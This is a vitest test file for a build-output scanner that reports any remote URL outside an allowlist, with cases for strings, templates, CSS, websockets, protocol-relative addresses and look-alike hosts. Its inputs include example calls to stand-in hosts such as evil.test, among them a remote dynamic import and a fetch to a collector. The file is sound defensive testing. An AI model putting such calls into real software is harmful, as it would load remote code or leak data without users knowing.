/* The built output holds no remote address outside scripts/scan-build-urls.mjs's
   allowlist (ADR-0100). The first tests pin the matcher; the last reads the real
   build, so run npm run build before npm test, as for csp.test.ts. */
import { existsSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { expect, test } from 'vitest';
import { disallowedUrls, scanBuiltUrls } from '../../../scripts/scan-build-urls.mjs';

const BUILD = fileURLToPath(new URL('../../../build', import.meta.url));

test('a remote address in a bundle is reported, in a string, a template or CSS', () => {
  expect(disallowedUrls('fetch("https://collector.example.net/ping?x=1")')).toEqual(['https://collector.example.net/ping?x=1']);
  expect(disallowedUrls('const u=`http://evil.test:8080/a`')).toEqual(['http://evil.test:8080/a']);
  expect(disallowedUrls('a{background:url(https://cdn.jsdelivr.net/x.png)}')).toEqual(['https://cdn.jsdelivr.net/x.png']);
});

test('websocket, ftp and protocol-relative addresses are reported', () => {
  expect(disallowedUrls('new WebSocket("wss://evil.test/s")')).toEqual(['wss://evil.test/s']);
  expect(disallowedUrls('x="ftp://evil.test/f"')).toEqual(['ftp://evil.test/f']);
  expect(disallowedUrls('import("//evil.test/m.js")')).toEqual(['//evil.test/m.js']);
  expect(disallowedUrls('a{background:url(//evil.test/x.png)}')).toEqual(['//evil.test/x.png']);
});

test('a comfort list link template is allowed only behind its own scheme test', () => {
  expect(disallowedUrls('function W(s){return/^https?:/i.test(s)?s:`https://${s}`}')).toEqual([]);
  expect(disallowedUrls('function W(s,t){return/^https?:/i.test(t)?s:`https://${s}`}')).toEqual(['https://${s}']);
  expect(disallowedUrls('function W(s){return`https://${s}`}')).toEqual(['https://${s}']);
  expect(disallowedUrls('function W(s){return/^https?:/i.test(s)?s:`https://${s}/x`}')).toEqual(['https://${s}/x']);
  expect(disallowedUrls('function W(s){return/^https?:/i.test(s)?s:`http://${s}`}')).toEqual(['http://${s}']);
});

test('a template URL is reported, except the one pdf.js shape', () => {
  expect(disallowedUrls('fetch(`https://${"evil.example"}/x`)')).toEqual(['https://${']);
  expect(disallowedUrls('fetch(`https://${h}.evil.example/x`)')).toEqual(['https://${h}.evil.example/x']);
  expect(disallowedUrls('fetch(`http://${x}`)')).toEqual(['http://${x}']);
  expect(disallowedUrls('c.startsWith("www.")){const i=c.match(/\\./g);(i==null?void 0:i.length)>=2&&(c=`http://${c}`)}')).toEqual([]);
  // Rolldown's minifier quotes the same test with backticks.
  expect(disallowedUrls('e.startsWith(`www.`)){let t=e.match(/\\./g);(t==null?void 0:t.length)>=2&&(e=`http://${e}`)}')).toEqual([]);
});

test('a listed host or exact address passes, a look-alike or a neighbour does not', () => {
  expect(disallowedUrls('xmlns="http://www.w3.org/2000/svg" https://github.com/engender-app/engender')).toEqual([]);
  expect(disallowedUrls('https://www.w3.org.evil.test/a https://notgithub.com/')).toEqual(['https://www.w3.org.evil.test/a', 'https://notgithub.com/']);
  // Listed as text for a licence, so only that exact address.
  expect(disallowedUrls('https://lukeed.com https://lukeed.com/x https://github.com/antfu/other')).toEqual(['https://lukeed.com/x', 'https://github.com/antfu/other']);
  expect(disallowedUrls('https://github.com/zloirock/core-js-evil')).toEqual(['https://github.com/zloirock/core-js-evil']);
});

test.skipIf(!existsSync(BUILD))('the real build has no remote address outside the allowlist', () => {
  expect(scanBuiltUrls(BUILD)).toEqual([]);
});
